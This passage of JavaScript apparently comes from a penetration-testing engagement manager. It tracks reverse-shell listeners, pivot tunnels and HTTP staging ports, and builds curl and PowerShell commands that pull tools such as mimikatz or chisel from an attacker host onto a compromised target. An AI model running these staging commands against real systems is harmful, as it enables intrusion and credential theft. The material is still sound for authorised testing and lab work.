          if (pfTs > 0 && pfTs <= relTs) return false;
        }
      }
      if (opts.fromHistory) return false;
      return true;
    }

    if (/===\s*OBOL KALI PORTS\s*===/i.test(blob)) {
      syncFromSsSnapshot(eng, out || blob, opts);
    }

    var httpServeMatch = /Serving HTTP on\s+\S+\s+port\s+(\d+)\b/i.exec(out)
      || /\bhttp\.server\s+(\d+)\b/i.exec(cmd);
    var hasBindErr = /Errno 98|Address already in use|Only one usage of each socket address|bind:\s*address already in use|listen tcp[^\r\n]*bind:\s*address already in use/i.test(out);

    var fuserRe = /\bfuser\s+(?:-[A-Za-z]*k[A-Za-z]*\s+)*(\d{1,5})\/tcp\b/gi;
    var fuserMatch;
    var hasFuserErr = /Operation not permitted|Cannot kill/i.test(out);
    while ((fuserMatch = fuserRe.exec(blob)) !== null) {
      var fp = cleanPort(fuserMatch[1]);
      if (!fp || hasFuserErr || hasBindErr) continue;
      var fEnt = p.entries[fp];
      if (!fEnt || (fEnt.role !== 'pivot-tunnel' && fEnt.role !== 'Pivot Relay')) {
        delete p.entries[fp];
        p.clearedPorts[fp] = stampNow;
      }
    }

    if (httpServeMatch && !hasBindErr) {
      var hp = cleanPort(httpServeMatch[1]);
      if (hp && canClaimPort(hp)) {
        _reserveHttpStaging(eng, hp, _extractServeDir(cmd), ip, stampNow);
      }
    } else if (httpServeMatch && hasBindErr) {
      var conflictPort = cleanPort(httpServeMatch[1]);
      if (conflictPort) {
        var existingConflict = p.entries[conflictPort];
        if (canClaimPort(conflictPort) && (!existingConflict || !existingConflict.protected)) {
          reservePort(eng, conflictPort, {
            status: 'conflict',
            role: 'http-staging',
            tool: 'Local Process',
            owner: 'external / busy',
            label: 'Port ' + conflictPort + ' conflict (Address already in use)',
            protected: false,
            now: stampNow
          });
        }
        var rotPool = ['8000', '8080', '8888', '8443', '9090'];
        var nextFree = '';
        for (var rpi = 0; rpi < rotPool.length; rpi++) {
          var candP = rotPool[rpi];
          if (candP === conflictPort) continue;
          var ent = p.entries[candP];
          if (!ent || ent.status === 'free' || ent.status === 'closed') {
            nextFree = candP;
            break;
          }
        }
        if (!nextFree) nextFree = conflictPort === '8080' ? '8888' : '8080';
        p.lastAutoRotatedPort = nextFree;
        if (p.pinnedStagingPort === conflictPort) {
          p.pinnedStagingPort = nextFree;
        }
        if (eng.ui && eng.ui.stagingPortByAction && typeof eng.ui.stagingPortByAction === 'object') {
          var spaKeys = Object.keys(eng.ui.stagingPortByAction);
          for (var spki = 0; spki < spaKeys.length; spki++) {
            if (cleanPort(eng.ui.stagingPortByAction[spaKeys[spki]]) === conflictPort) {
              eng.ui.stagingPortByAction[spaKeys[spki]] = nextFree;
            }
          }
        }
      }
    }

    var rawLhost = String((eng.params && (eng.params.lhost || eng.params.attacker_ip)) || (eng.arsenal && eng.arsenal.lhost) || '').trim();
    var cleanLhost = (/^(?:\d{1,3}\.){3}\d{1,3}$/.test(rawLhost) && rawLhost !== '0.0.0.0' && rawLhost !== '127.0.0.1' && rawLhost !== ip) ? rawLhost : '';
    if (cleanLhost && !/KeyboardInterrupt|Shutting down server/i.test(out)) {
      var escLhost = cleanLhost.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      var fetchRe = new RegExp('http://' + escLhost + '(?::(\\d{1,5}))?\\/([^\\s"\'<>|;&)]*)', 'i');
      var fetchCmdM = fetchRe.exec(cmd);
      var fetchOutM = fetchCmdM ? null : fetchRe.exec(out);
      var fetchM = fetchCmdM || fetchOutM;
      var fetchFailRe = /Connection refused|Failed to establish a new connection|Unable to connect to the remote server|timed? out|Network is unreachable|No route to host|(?:\(404\)|404)\s+Not Found|Errno 111|curl:\s*\((?:7|22|28)\)/i;
      if (fetchM && !fetchFailRe.test(out)) {
        var fetchPort = cleanPort(fetchM[1] || '80');
        if (fetchPort && canClaimPort(fetchPort)) {
          var existingFetch = p.entries[fetchPort];
          if (!existingFetch || existingFetch.status === 'free' || existingFetch.status === 'closed' || existingFetch.reclaimable) {
            var fetchLine = cmd;
            if (!fetchCmdM && fetchOutM) {
              var fIdx = fetchOutM.index;
              var lineStart = out.lastIndexOf('\n', fIdx) + 1;
              var lineEnd = out.indexOf('\n', fIdx);
              fetchLine = out.slice(lineStart, lineEnd < 0 ? out.length : lineEnd);
            }
            var urlPath = String(fetchM[2] || '').split(/[?#]/)[0];
            var urlPathBasename = urlPath.split('/').pop() || '';
            var isKnownArsenalFile = /^(?:winpeas|linpeas|linenum|pspy|les\.sh|lse\.sh|agent(?:\.exe)?|chisel(?:\.exe)?|printspoofer|godpotato|juicypotato|sweetpotato|powerview|powerup|privesccheck|sharphound|mimikatz|rubeus|seatbelt|accesschk|certify|procdump|watson|whisker|krbrelayup|sharpgpoabuse|sharpwsus|sharpsccm|lazagne|snaffler|runascs|powercat|powermad|plink|nc64|nc\.exe|domainpasswordspray|invoke-conptyshell|azure-adconnect)/i.test(urlPathBasename);
            var servesFromTmp = /(?:--directory|-d)\s+['"]?\/tmp\b|\bcd\s+['"]?\/tmp\b/i.test(fetchLine);
            var fetchServesArsenal = !/^(?:msf|rev|shell|payload)\b/i.test(urlPathBasename) && !servesFromTmp && (isKnownArsenalFile || !/\/tmp\b/i.test(fetchLine));
            reservePort(eng, fetchPort, {
              status: 'in_use',
              role: 'http-staging',
              tool: 'HTTP Server',
              owner: 'python3 http.server',
              label: fetchServesArsenal ? 'Arsenal HTTP Server' : 'HTTP Server (staging)',
              target: ip,
              dir: '',
              servesArsenal: fetchServesArsenal,
              protected: false,
              reclaimable: false,
              now: stampNow,
              lastVerifiedAt: stampNow
            });
          } else if (existingFetch.role === 'http-staging' || existingFetch.role === 'HTTP Server') {
            existingFetch.lastVerifiedAt = stampNow;
          }
        }
      }
    }

    if (/"GET\s+\/[^\r\n"]*"\s+(?:200|206|304)\b/.test(out)) {
      var eKeys = Object.keys(p.entries);
      for (var hi = 0; hi < eKeys.length; hi++) {
        var he = p.entries[eKeys[hi]];
        if (he && he.role === 'http-staging') he.lastVerifiedAt = stampNow;
      }
    }

    if (/KeyboardInterrupt|Shutting down server/i.test(out)) {
      var kKeys = Object.keys(p.entries);
      for (var ki = 0; ki < kKeys.length; ki++) {
        var ke = p.entries[kKeys[ki]];
        if (ke && ke.role === 'http-staging' && (!httpServeMatch || cleanPort(httpServeMatch[1]) === kKeys[ki])) {
          delete p.entries[kKeys[ki]];
          p.clearedPorts[kKeys[ki]] = stampNow;
        }
      }
    }

    var rootTargets = collectRootFlagTargets(eng, parsedFacts);
    var exitRe = /\b(?:Closing session|Session \[\d+\] closed|Exiting Penelope|Exiting\.\.\.)\b/gi;
    var exM, lastExitIdx = -1;
    while ((exM = exitRe.exec(out)) !== null) lastExitIdx = exM.index;
    var lsnStartRe = /\b(?:Listening(?:\s+for\s+reverse\s+shells)?\s+on|bound\s+to)\b/gi;
    var lsM, lastListenIdx = -1;
    while ((lsM = lsnStartRe.exec(out)) !== null) lastListenIdx = lsM.index;
    var listenerExited = Boolean(lastExitIdx >= 0 && lastListenIdx < lastExitIdx);

    var rawLp = (!hasBindErr && !/ligolo-proxy/i.test(blob)) ? extractListenerPort(cmd, out) : '';
    var lp = listenerExited ? '' : rawLp;
    if (!hasBindErr && !listenerExited && /\bligolo-proxy\b/i.test(blob)) {
      var ligBindM = /(?:Listening(?:\s+for[^\r\n]*)?\s+on|bound\s+to)\s+\S*?:(\d{1,5})\b/i.exec(out)
        || /-laddr\s+[^\s:]*:(\d{1,5})\b/i.exec(cmd);
      var ligBindPort = cleanPort((ligBindM && ligBindM[1]) || '11601');
      if (ligBindPort && canClaimPort(ligBindPort)) {
        reservePort(eng, ligBindPort, {
          status: 'listening',
          role: 'pivot-tunnel',
          subRole: 'ligolo',
          tool: 'Ligolo',
          owner: 'ligolo relay',
          label: 'Ligolo Proxy (' + (ip || 'Kali') + ')',
          target: ip,
          protected: true,
          now: stampNow,
          lastVerifiedAt: stampNow
        });
      }
    } else if (!hasBindErr && !listenerExited && /\bchisel(?:\.exe)?\s+server\b|server:\s+Listening on\s+https?:\/\//i.test(blob)) {
      var chBindM = /Listening on\s+https?:\/\/[^:\s]+:(\d{2,5})\b/i.exec(out)
        || /\bchisel\s+server\b[^\r\n]*?(?:-p|--port)\s+(\d{2,5})\b/i.exec(cmd);
      var chBindPort = cleanPort(chBindM && chBindM[1]);
      if (chBindPort && canClaimPort(chBindPort)) {
        reservePort(eng, chBindPort, {
          status: 'listening',
          role: 'pivot-tunnel',
          subRole: 'chisel',
          tool: 'Chisel',
          owner: 'chisel relay',
          label: 'Chisel Server' + (ip ? ' (' + ip + ')' : ''),
          target: ip,
          protected: true,
          now: stampNow,
          lastVerifiedAt: stampNow
        });
      }
    }
    var connM = /(?:Connection received on|connect to\s+\[[^\]]+\]\s+from\s+[^\[]+\[?(\d{1,3}(?:\.\d{1,3}){3})?\]?|\[New\s+Reverse\s+Shell\]\s*(?:->|=>)\s*[^\r\n]*?(\d{1,3}(?:\.\d{1,3}){3}))\s*(\d{2,5})?/i.exec(out);
    if (listenerExited && !connM) {
      var exitPortM = /\b(?:Closing session|Session \[\d+\] closed|Exiting Penelope|Exiting\.\.\.)[^\r\n]{0,60}?(?::|\bport\s+)(\d{1,5})\b/i.exec(out);
      var explicitExitPort = cleanPort(rawLp || (exitPortM && exitPortM[1]) || '');
      if (explicitExitPort && p.entries[explicitExitPort] && (p.entries[explicitExitPort].role === 'shell-listener' || p.entries[explicitExitPort].role === 'Shell Listener')) {
        delete p.entries[explicitExitPort];
        p.clearedPorts[explicitExitPort] = stampNow;
      } else {
        var isPenExit = /Exiting Penelope|Session \[\d+\] closed|Closing session/i.test(out);
        var slKeys = Object.keys(p.entries).filter(function (sk) {
          var se = p.entries[sk];
          return se && (se.role === 'shell-listener' || se.role === 'Shell Listener');
        });
        var matchedExitKeys = slKeys.filter(function (sk) {
          var se = p.entries[sk];
          if (se.reclaimable) return !isPenExit || !se.tool || se.tool === 'Penelope' || se.tool === 'Shell Listener';
          if (ip && se.target === ip) return true;
          if (/Exiting Penelope/i.test(out) && se.tool === 'Penelope') return true;
          return false;
        });
        if (!matchedExitKeys.length && slKeys.length === 1) {
          matchedExitKeys = slKeys;
        }
        for (var mei = 0; mei < matchedExitKeys.length; mei++) {
          var mk = matchedExitKeys[mei];
          delete p.entries[mk];
          p.clearedPorts[mk] = stampNow;
        }
      }
    }

    var detectedLsnTool = extractListenerTool(cmd, out);
    var penMaxCmd = extractPenelopeMaxSessions(cmd);
    var penSess = extractPenelopeSessions(out);
    var hasPenSessionLine = /\|\s*(?:Raw|Pty)\s*\|/i.test(out);
    var hasFreshListenStart = /\bListening(?:\s+for\s+reverse\s+shells)?\s+on\b/i.test(out);
    if (lp && canClaimPort(lp)) {
      var prevLpEnt = p.entries[lp];
      var caught = Boolean(connM) || hasPenSessionLine || penSess.count > 0 || hasHostFoothold(parsedFacts, ip);
      var lpRooted = Boolean(ip && rootTargets[ip]);
      var nextMaxSess = penMaxCmd || (prevLpEnt && prevLpEnt.maxSessions) || (detectedLsnTool === 'Penelope' ? 5 : 0);
      var nextSessCnt = undefined;
      if (detectedLsnTool === 'Penelope') {
        if (penSess.hasTable) {
          nextSessCnt = penSess.count;
        } else if (hasFreshListenStart) {
          nextSessCnt = penSess.count;
        } else {
          var prevCnt = (prevLpEnt && !prevLpEnt.reclaimable && Number(prevLpEnt.sessionCount) > 0) ? Number(prevLpEnt.sessionCount) : 0;
          if (penSess.rawNew > 0 || penSess.diedCount > 0) {
            nextSessCnt = Math.max(0, prevCnt + (penSess.rawNew || 0) - (penSess.diedCount || 0));
          } else if (caught && !prevCnt) {
            nextSessCnt = 1;
          } else {
            nextSessCnt = prevCnt;
          }
        }
      }
      reservePort(eng, lp, {
        status: caught ? 'in_use' : 'listening',
        role: 'shell-listener',
        tool: detectedLsnTool,
        owner: caught ? ('Reverse Shell' + (ip ? ' (' + ip + ')' : '')) : detectedLsnTool,
        label: caught ? ('Live Shell' + (ip ? ' -> ' + ip : '')) : ('Listening' + (ip ? ' for ' + ip : '')),
        target: ip,
        maxSessions: nextMaxSess || undefined,
        sessionCount: nextSessCnt,
        protected: caught && !lpRooted,
        reclaimable: lpRooted,
        now: stampNow,
        lastVerifiedAt: stampNow
      });
    } else if ((connM || penSess.count > 0 || penSess.diedCount > 0) && !lp) {
      var fromIp = (connM && (connM[1] || connM[2])) || ip;
      var lKeys = Object.keys(p.entries);
      var matchedExisting = false;
      for (var li = 0; li < lKeys.length; li++) {
        var le = p.entries[lKeys[li]];
        if (le && le.role === 'shell-listener' && (le.status === 'listening' || le.tool === 'Penelope') && (!fromIp || !le.target || le.target === fromIp || (Array.isArray(le.targets) && le.targets.indexOf(fromIp) >= 0))) {
          var leTarget = le.target || fromIp;
          var leRooted = Boolean(leTarget && rootTargets[leTarget]);
          if (connM || penSess.count > 0) le.status = 'in_use';
          le.protected = (le.status === 'in_use') && !leRooted;
          le.reclaimable = leRooted;
          le.target = leTarget;
          if (detectedLsnTool && detectedLsnTool !== 'Shell Listener') le.tool = detectedLsnTool;
          else if (!le.tool) le.tool = detectedLsnTool;
          if (le.tool === 'Penelope') {
            if (penMaxCmd > 0) le.maxSessions = penMaxCmd;
            else if (!le.maxSessions) le.maxSessions = 5;
            if (penSess.hasTable) le.sessionCount = penSess.count;
            else if (penSess.rawNew > 0 || penSess.diedCount > 0) le.sessionCount = Math.max(0, Number(le.sessionCount || 0) + (penSess.rawNew || 0) - (penSess.diedCount || 0));
            else if (connM) le.sessionCount = Math.max(1, Number(le.sessionCount || 0) + 1);
            if (leTarget) {
              le.targets = Array.isArray(le.targets) ? le.targets : [];
              if (le.targets.indexOf(leTarget) < 0) le.targets.push(leTarget);
            }
          }
          le.label = 'Live Shell' + (le.target ? ' -> ' + le.target : '');
          le.lastVerifiedAt = stampNow;
          matchedExisting = true;
        }
      }
      if (!matchedExisting && fromIp && detectedLsnTool === 'Penelope') {
        var penKeys = lKeys.filter(function (pk) {
          var pe = p.entries[pk];
          return pe && pe.role === 'shell-listener' && pe.tool === 'Penelope' && !pe.reclaimable && pe.status !== 'conflict';
        });
        if (penKeys.length === 1) {
          var penEnt = p.entries[penKeys[0]];
          penEnt.targets = Array.isArray(penEnt.targets) ? penEnt.targets : (penEnt.target ? [penEnt.target] : []);
          if (penEnt.targets.indexOf(fromIp) < 0) penEnt.targets.push(fromIp);
          penEnt.target = fromIp;
          if (penMaxCmd > 0) penEnt.maxSessions = penMaxCmd;
          else if (!penEnt.maxSessions) penEnt.maxSessions = 5;
          if (penSess.hasTable) penEnt.sessionCount = penSess.count;
          else if (penSess.rawNew > 0 || penSess.diedCount > 0) penEnt.sessionCount = Math.max(0, Number(penEnt.sessionCount || 0) + (penSess.rawNew || 0) - (penSess.diedCount || 0));
          else if (connM) penEnt.sessionCount = Math.max(1, Number(penEnt.sessionCount || 0) + 1);
          penEnt.reclaimable = Boolean(rootTargets[fromIp] && penEnt.targets.every(function (t) { return rootTargets[t]; }));
          penEnt.protected = !penEnt.reclaimable;
          penEnt.label = 'Live Shell -> ' + fromIp;
          penEnt.lastVerifiedAt = stampNow;
        }
      }
    }

    var sawFoothold = false;
    for (var fi = 0; fi < factsArr.length; fi++) {
      var curFact = factsArr[fi];
      var fk = curFact && curFact.kind;
      var fv = (curFact && curFact.value) || {};
      var fNow = toTsMs((curFact && (curFact.created_at || curFact.at)) || 0) || stampNow;
      if (/^(?:foothold\.|access\.(?:shell|system|root)$)/.test(fk || '')) sawFoothold = true;
      if (fk === 'listener.open' && curFact.state !== 'refuted' && !hasBindErr && !listenerExited) {
        var loPort = cleanPort(fv.port || fv.lport);
        if (loPort && canClaimPort(loPort, curFact)) {
          var loScope = String(curFact.scope || '');
          var loTarget = (loScope.indexOf('host:') === 0 && loScope !== 'host:target') ? loScope.slice(5).trim() : ip;
          var loRooted = Boolean(loTarget && rootTargets[loTarget]);
          var existingLo = p.entries[loPort];
          if (!existingLo || (existingLo.role !== 'pivot-tunnel' && existingLo.role !== 'http-staging')) {
            var loCaught = Boolean(connM) || hasHostFoothold(parsedFacts, loTarget) || Boolean(existingLo && existingLo.status === 'in_use');
            var loTool = (detectedLsnTool && detectedLsnTool !== 'Shell Listener')
              ? detectedLsnTool
              : ((existingLo && existingLo.tool) || detectedLsnTool);
            reservePort(eng, loPort, {
              status: loCaught ? 'in_use' : 'listening',
              role: 'shell-listener',
              tool: loTool,
              owner: loCaught ? ('Reverse Shell' + (loTarget ? ' (' + loTarget + ')' : '')) : loTool,
              label: loCaught ? ('Live Shell' + (loTarget ? ' -> ' + loTarget : '')) : ('Listening' + (loTarget ? ' for ' + loTarget : '')),
              target: loTarget,
              protected: loCaught && !loRooted,
              reclaimable: loRooted,
              now: fNow,
              lastVerifiedAt: fNow
            });
          }
        }
      }
      if (fk === 'pivot.tunnel.active' && curFact.state !== 'refuted') {
        var tp = cleanPort(fv.port) || (fv.type === 'ligolo' ? '11601' : (fv.type === 'chisel' ? '8080' : ''));
        if (tp && canClaimPort(tp, curFact)) {
          reservePort(eng, tp, {
            status: 'in_use',
            role: 'pivot-tunnel',
            subRole: fv.type || 'tunnel',
            tool: fv.type === 'ligolo' ? 'Ligolo' : (fv.type === 'chisel' ? 'Chisel' : (fv.type || 'Pivot Relay')),
            owner: (fv.type || 'pivot') + ' relay',
            label: (fv.type === 'ligolo' ? 'Ligolo Relay' : (fv.type === 'chisel' ? 'Chisel Server' : 'Pivot Relay')) + (fv.pivot ? ' (' + fv.pivot + ')' : ''),
            target: fv.pivot || ip,
            protected: true,
            now: fNow,
            lastVerifiedAt: fNow
          });
        }
        var sp = cleanPort(fv.socks_port || (fv.type === 'chisel' || fv.type === 'ssh-dynamic' ? '1080' : ''));
        if (sp && (fv.socks_port || fv.type === 'ssh-dynamic' || (fv.type === 'chisel' && !Array.isArray(fv.forwards))) && canClaimPort(sp, curFact)) {
          reservePort(eng, sp, {
            status: 'in_use',
            role: 'pivot-tunnel',
            subRole: 'socks',
            tool: fv.type === 'chisel' ? 'Chisel' : (fv.type === 'ssh-dynamic' ? 'SSH' : 'SOCKS5'),
            owner: 'SOCKS5 Proxy',
            label: 'SOCKS5 Proxy (:' + sp + ')',
            target: fv.pivot || ip,
            protected: true,
            now: fNow,
            lastVerifiedAt: fNow
          });
        }
      }
      if (fk === 'pivot.ports' && Array.isArray(fv.forwards)) {
        for (var pfi = 0; pfi < fv.forwards.length; pfi++) {
          var fwdObj = fv.forwards[pfi] || {};
          var fwdLp = cleanPort(fwdObj.local_port || fwdObj.localPort);
          var fwdRp = cleanPort(fwdObj.remote_port || fwdObj.remotePort);
          var fwdRh = String(fwdObj.remote_host || fwdObj.remoteHost || '127.0.0.1').trim();
          if (!fwdLp || !fwdRp || !canClaimPort(fwdLp, curFact)) continue;
          var isRoutableRh = /^\d{1,3}(?:\.\d{1,3}){3}$/.test(fwdRh) && !/^127\./.test(fwdRh) && fwdRh !== '0.0.0.0';
          var owningTarget = isRoutableRh ? fwdRh : ip;
          p.forwards[fwdLp] = {
            localPort: fwdLp,
            target: owningTarget,
            pivotHost: ip,
            remoteHost: fwdRh,
            remotePort: fwdRp,
            tool: fv.via || 'port-forward',
            updatedAt: fNow
          };
          reservePort(eng, fwdLp, {
            status: 'in_use',
            role: 'port-forward',
            tool: fv.via || 'Port Forward',
            owner: (fv.via || 'tunnel') + ' forward',
            label: 'Forward :' + fwdLp + ' -> ' + (owningTarget || fwdRh) + ':' + fwdRp,
            target: owningTarget,
            protected: true,
            now: fNow,
            lastVerifiedAt: fNow
          });
        }
      }
      if (fk === 'blocker.port_in_use') {
        var bp = cleanPort(fv.port);
        if (bp && canClaimPort(bp, curFact)) {
          var existingBusy = p.entries[bp];
          if (!existingBusy || !existingBusy.protected) {
            reservePort(eng, bp, {
              status: 'conflict',
              role: (existingBusy && existingBusy.role) || fv.commandRole || 'busy-socket',
              tool: (existingBusy && existingBusy.tool) || 'Local Process',
              owner: (existingBusy && existingBusy.owner) || 'Local Process',
              label: (existingBusy && existingBusy.label) || ('Port :' + bp + ' Busy'),
              protected: Boolean(existingBusy && existingBusy.protected),
              now: fNow,
              lastVerifiedAt: fNow
            });
          }
        }
      }
    }

    if (sawFoothold && ip && !listenerExited) {
      var ipRooted = Boolean(rootTargets[ip]);
      var pKeys = Object.keys(p.entries);
      for (var pi = 0; pi < pKeys.length; pi++) {
        var pe = p.entries[pKeys[pi]];
        if (pe && pe.role === 'shell-listener' && pe.status === 'listening' && (!pe.target || pe.target === ip)) {
          pe.status = 'in_use';
          pe.protected = !ipRooted;
          pe.reclaimable = ipRooted;
          pe.target = ip;
          if (detectedLsnTool && detectedLsnTool !== 'Shell Listener') pe.tool = detectedLsnTool;
          else if (!pe.tool) pe.tool = detectedLsnTool;
          pe.label = 'Live Shell -> ' + ip;
          pe.lastVerifiedAt = now;
        }
      }
    }
    reclaimRootedListeners(eng, rootTargets);
  }

  function conflictDoctorDiagnosis(eng, blockerVal, targetFacts, targetIp) {
    var p = ensure(eng);
    var bv = blockerVal || {};
    var port = cleanPort(bv.port);
    var ent = port ? p.entries[port] : null;
    var isProtected = Boolean(ent && ent.protected);
    var role = bv.commandRole || (ent && ent.role) || 'callback';
    var nextPort = role === 'http-staging'
      ? resolveStagingPort(eng, targetFacts, { target: targetIp, servesArsenal: false }).port
      : resolveLport(eng, targetFacts, { target: targetIp }).port;
    if (nextPort === port) nextPort = role === 'http-staging' ? '8081' : '8443';
    return {
      port: port || '443',
      isProtected: isProtected,
      ownerLabel: ent ? (ent.label || ent.owner || ent.role || 'Active Session') : 'Local Socket',
      commandRole: role,
      nextFreePort: nextPort,
      allowKillHint: !isProtected
    };
  }

  function targetFirewallSummary(targetIp, targetFacts, eng) {
    var eg = extractEgressInfo(targetFacts, targetIp);
    var inBand = shouldPreferInBand(eng, targetFacts, targetIp);
    var state = 'unknown';
    var label = '';
    if (eg.allTcpBlocked) {
      state = 'blocked';
      label = 'Egress: All TCP Blocked (In-Band)';
    } else if (eg.allowedPorts && eg.allowedPorts.length) {
      state = 'restricted';
      label = 'Egress: :' + eg.allowedPorts.slice(0, 4).join(', :') + ' Only';
    } else if (eg.hasEgressBlocker) {
      state = 'restricted';
      label = 'Egress: Restricted (Probe Needed)';
    } else if (eg.inboundBlocked.length) {
      state = 'inbound-filtered';
      label = 'FW: Inbound :' + eg.inboundBlocked.slice(0, 3).join(', :') + ' Filtered';
    } else if (eg.fwProfile) {
      var anyOn = Boolean(eg.fwProfile.active || eg.fwProfile.domain === 'ON' || eg.fwProfile.private === 'ON' || eg.fwProfile.public === 'ON');
      state = anyOn ? 'active' : 'off';
      label = anyOn ? 'FW: Active (Outbound Open)' : 'FW: Disabled';
    }
    return {
      state: state,
      label: label,
      preferInBand: inBand,
      egress: eg
    };
  }

  function escHtml(s) {
    return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
    });
  }

  function targetFirewallBadge(targetIp, targetFacts, eng) {
    var sum = targetFirewallSummary(targetIp, targetFacts, eng);
    if (sum.state === 'unknown' && !sum.preferInBand) return '';
    var cls = sum.state === 'blocked' ? 'pfw-badge-danger'
      : (sum.state === 'restricted' || sum.state === 'inbound-filtered' ? 'pfw-badge-warn' : 'pfw-badge-ok');
    var txt = sum.label || (sum.preferInBand ? 'In-Band Preferred' : '');
    if (!txt) return '';
    return '<span class="pfw-posture-pill ' + cls + '" title="' + escHtml(txt) + '">' + escHtml(txt) + '</span>';
  }

  function resolveTargetStagingPath(st, fileName, isWin, opts) {
    opts = opts || {};
    if (opts.dstPath != null && String(opts.dstPath).trim() !== '') {
      var expDst = String(opts.dstPath).trim();
      return {
        isCwd: false,
        dstPath: expDst,
        targetFileName: expDst.split(/[\\/]/).pop() || fileName
      };
    }
    if (opts.cmdText != null && String(opts.cmdText).trim() !== '') {
      var cmdStr = String(opts.cmdText);
      var stRe = (st && st.re && typeof st.re.test === 'function') ? st.re : null;
      var matchesToolBase = function (base) {
        var b = String(base || '').trim();
        if (!b) return false;
        if (b.toLowerCase() === fileName.toLowerCase()) return true;
        if (stRe && stRe.test(b)) return true;
        return false;
      };
      if (isWin) {
        var winAbsRe = /([A-Za-z]:\\(?:[^"\r\n|<>?*:\s'`;()]+\\)+([A-Za-z0-9_.-]+))/g;
        var wm;
        while ((wm = winAbsRe.exec(cmdStr)) !== null) {
          if (matchesToolBase(wm[2])) {
            return { isCwd: false, dstPath: wm[1], targetFileName: wm[2] };
          }
        }
      } else {
        var linAbsRe = /(\/(?:tmp|dev\/shm|var\/tmp|opt|home|root|var\/www)(?:\/[A-Za-z0-9_.-]+)*\/([A-Za-z0-9_.-]+))/g;
        var lm;
        while ((lm = linAbsRe.exec(cmdStr)) !== null) {
          if (matchesToolBase(lm[2])) {
            return { isCwd: false, dstPath: lm[1], targetFileName: lm[2] };
          }
        }
        var linVarRe = /(?:\$\{?[A-Za-z_][A-Za-z0-9_]*\}?)\/([A-Za-z0-9_.-]+)/g;
        var lvm;
        while ((lvm = linVarRe.exec(cmdStr)) !== null) {
          if (matchesToolBase(lvm[1])) {
            return { isCwd: false, dstPath: '/tmp/' + lvm[1], targetFileName: lvm[1] };
          }
        }
      }
      var targetFileName = fileName;
      var relMatches = [];
      var relRe = /(?:^|[\s"'`;&|()]|\.\\|\.\/)([A-Za-z0-9_.-]+(?:\.(?:exe|ps1|sh|bat|dll))?)\b/gi;
      var rm;
      while ((rm = relRe.exec(cmdStr)) !== null) {
        if (matchesToolBase(rm[1])) relMatches.push(rm[1]);
      }
      if (relMatches.length > 0) {
        var exactMatch = relMatches.filter(function (x) { return x.toLowerCase() === fileName.toLowerCase(); })[0];
        if (exactMatch) {
          targetFileName = fileName;
        } else if (/\./.test(relMatches[0]) || !isWin) {
          targetFileName = relMatches[0];
        }
      }
      if (!isWin) {
        return {
          isCwd: false,
          dstPath: '/tmp/' + targetFileName,
          targetFileName: targetFileName
        };
      }
      return {
        isCwd: true,
        dstPath: '.\\' + targetFileName,
        targetFileName: targetFileName
      };
    }
    return {
      isCwd: false,
      dstPath: isWin ? ('C:\\Windows\\Temp\\' + fileName) : ('/tmp/' + fileName),
      targetFileName: fileName
    };
  }

  function buildStagePlan(st, opts) {
    opts = opts || {};
    var eng = opts.engagement || (OBOL.store && OBOL.store.active ? OBOL.store.active() : null);
    var targetIp = String(opts.target || opts.tgtIp || (eng && eng.activeTarget) || "").trim();
    var facts = opts.facts || opts.targetFacts || (targetIp && OBOL.store && OBOL.store.factSetForTarget ? OBOL.store.factSetForTarget(targetIp) : (eng && eng.facts)) || [];
    var engVpnLhost = String((eng && eng.params && eng.params.lhost) || (eng && eng.arsenal && eng.arsenal.lhost) || "").trim();
    var lhost = String(opts.lhost || engVpnLhost || "LHOST").trim();
    var pivCbIp = (!opts.forceVpnLhost && targetIp && OBOL.command && typeof OBOL.command.resolvePivotCallbackIp === 'function'
      && (!opts.lhost || opts.lhost === engVpnLhost))
      ? OBOL.command.resolvePivotCallbackIp(facts, eng, targetIp)
      : '';
    if (pivCbIp) lhost = pivCbIp;
    var wwwDir = String(opts.wwwdir || (eng && eng.arsenal && eng.arsenal.wwwdir) || "~/.obol/arsenal/www").trim();
    var rawStFile = Array.isArray(st) ? st[0] : (st && (st.filename || st.bin || st.file));
    var fileName = String(rawStFile || opts.file || "tool.bin").trim();
    var isWin = Boolean((st && !Array.isArray(st) && st.os === "windows") || opts.os === "windows" || opts.isWindows === true || /\.(?:exe|ps1|bat|dll)$/i.test(fileName));
    var tm = resolveTransferMode(eng, facts, targetIp, {
      hasEvilWinrm: opts.hasEvilWinrm,
      hasWinrmUploadFail: opts.hasWinrmUploadFail,
      isWin: isWin,
      forceInBand: opts.forceInBand
    });
    var inBand = (tm.mode === "inband");
    var useWinrmUpload = (tm.mode === "winrm-upload");
    var stPort = resolveStagingPort(eng, facts, { target: targetIp, servesArsenal: opts.servesArsenal !== false, now: opts.now });
    var portStr = String(tm.port || opts.port || stPort.port || "80");
    var needsSudo = parseInt(portStr, 10) < 1024;
    var sudoPfx = needsSudo ? "sudo " : "";
    var portSuffix = portStr === "80" ? "" : (":" + portStr);
    var srcPath = wwwDir.replace(/\/+$/, "") + "/" + fileName;
    var pathSpec = resolveTargetStagingPath(Array.isArray(st) ? null : st, fileName, isWin, opts);
    var isCwd = pathSpec.isCwd;
    var dstPath = pathSpec.dstPath;
    var targetFileName = pathSpec.targetFileName || fileName;
    var winInBandDst = isCwd ? ("$PWD\\" + targetFileName) : dstPath;
    var verifyCmd = [
      "ss -tln | grep -q \":", portStr, " \" && echo \"[+] Arsenal HTTP :", portStr, " active\"",
      " || (cd ", wwwDir, " && ", sudoPfx, "python3 -m http.server ", portStr, ")"
    ].join("");
    var startCmd = ["cd ", wwwDir, " && ", sudoPfx, "python3 -m http.server ", portStr].join("");
    var fetchCmd = isWin
      ? ["i", "wr -U", "ri http://", lhost, portSuffix, "/", fileName, " -Out", "File ", dstPath, " -UseBasic", "Parsing"].join("")
      : ["curl -fsSL http://", lhost, portSuffix, "/", fileName, " -o ", dstPath, " && chmod +x ", dstPath].join("");
    var inBandKali = isWin
      ? ["base64 -w0 ", srcPath, " ; echo"].join("")
      : ["gzip -c ", srcPath, " | base64 -w0 ; echo"].join("");
    var stgB64Val = '{{staged_b64}}';
    if (Array.isArray(facts)) {
      for (var sbi = facts.length - 1; sbi >= 0; sbi--) {
        var sbf = facts[sbi];
        if (sbf && sbf.state !== 'refuted' && sbf.kind === 'host.staged_b64' && sbf.value && sbf.value.b64) {
          stgB64Val = String(sbf.value.b64);
          break;
        }
      }
    } else if (facts && typeof facts.values === 'function') {
      var sbVals = facts.values('host.staged_b64') || [];
